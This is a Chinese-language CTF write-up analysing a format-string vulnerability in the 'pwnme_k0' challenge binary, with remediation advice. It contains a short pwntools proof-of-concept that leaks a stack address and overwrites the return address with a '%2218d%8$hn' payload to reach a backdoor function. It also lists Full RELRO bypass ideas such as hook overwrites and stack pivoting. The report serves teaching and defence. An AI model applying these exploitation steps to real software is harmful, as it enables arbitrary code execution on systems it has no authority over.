# 三个白帽-pwnme_k0 格式化字符串漏洞分析报告

## 1. 执行摘要

| 项目 | 详情 |
|------|------|
| 目标程序 | pwnme_k0 |
| 架构 | amd64 (64位) |
| 漏洞类型 | 格式化字符串漏洞 - 返回地址覆盖 |
| 安全保护 | Full RELRO, No Canary, NX, No PIE |
| 危害等级 | 高危 |
| 利用难度 | 中等 |

## 2. 漏洞概述

### 2.1 漏洞描述

程序启用了Full RELRO保护，GOT表不可写，无法使用传统的GOT劫持技术。但是程序没有Stack Canary保护，可以通过格式化字符串泄露栈地址，然后覆盖返回地址到后门函数获取shell。

### 2.2 漏洞成因

程序未对用户输入进行过滤，直接将其作为`printf`的格式字符串参数，且存在后门函数。

## 3. 安全保护分析

| 保护机制 | 状态 | 影响 |
|---------|------|------|
| RELRO | Full | GOT表只读，无法劫持 |
| Stack Canary | 未启用 | 可直接覆盖返回地址 |
| NX | 启用 | 无法执行栈上代码 |
| PIE | 未启用 | 程序地址固定 |

### 3.1 Full RELRO的影响

- GOT表只读，无法修改
- 无法使用传统的GOT劫持技术
- 需要使用其他技术(如返回地址覆盖)

## 4. 漏洞利用分析

### 4.1 利用策略

1. **泄露栈地址**: 使用`%6$p`泄露栈上地址
2. **计算返回地址位置**: 返回地址 = 泄露地址 - 0x38
3. **构造payload**: 使用`%hn`覆盖返回地址低字节
4. **触发利用**: 函数返回时跳转到后门函数

### 4.2 关键地址

| 地址 | 内容 | 用途 |
|------|------|------|
| 0x4008AA | 后门函数 | 跳转目标 |
| 泄露地址-0x38 | 返回地址 | 覆盖目标 |

### 4.3 部分覆盖技术

由于只需要覆盖返回地址的低2字节(从0x4008XX到0x4008AA)，可以使用`%hn`进行部分覆盖。

```
原返回地址: 0x00000000004008XX
目标地址:   0x00000000004008AA
只需覆盖:   低2字节 (0x08AA = 2218)
```

## 5. 漏洞验证

### 5.1 PoC

```python
# 泄露栈地址
sh.writeline(b"%6$p")
sh.recvuntil(b"0x")
leaked_addr = int(sh.recvline().strip(), 16)

# 计算返回地址
ret_addr = leaked_addr - 0x38

# 覆盖返回地址
sh.writeline(b"2")
sh.sendline(p64(ret_addr))
sh.writeline(b"%2218d%8$hn")

# 触发
sh.writeline(b"1")
```

### 5.2 预期结果

成功获取shell。

## 6. Full RELRO绕过技术

### 6.1 返回地址覆盖

- 前提: 需要泄露栈地址
- 方法: 覆盖返回地址到后门函数或ROP链

### 6.2 Hook函数覆盖

- 前提: 需要泄露libc地址
- 目标: `__malloc_hook`, `__free_hook`, `__realloc_hook`

### 6.3 栈迁移

- 前提: 需要控制栈内容
- 方法: 修改RBP实现栈迁移到可控区域

## 7. 影响范围

- 可以泄露栈地址
- 可以覆盖返回地址
- 可以执行任意代码

## 8. 修复建议

### 8.1 代码修复

```c
// 修复前
printf(input);

// 修复后
printf("%s", input);
```

### 8.2 移除后门

移除程序中的后门函数代码。

### 8.3 编译选项

```bash
# 启用Stack Canary
gcc -fstack-protector-strong -o pwnme_k0 pwnme_k0.c
```

## 9. 参考资料

- [CWE-134: Use of Externally-Controlled Format String](https://cwe.mitre.org/data/definitions/134.html)
- [Full RELRO Bypass Techniques](https://ctf-wiki.org/pwn/linux/user-mode/fmtstr/)
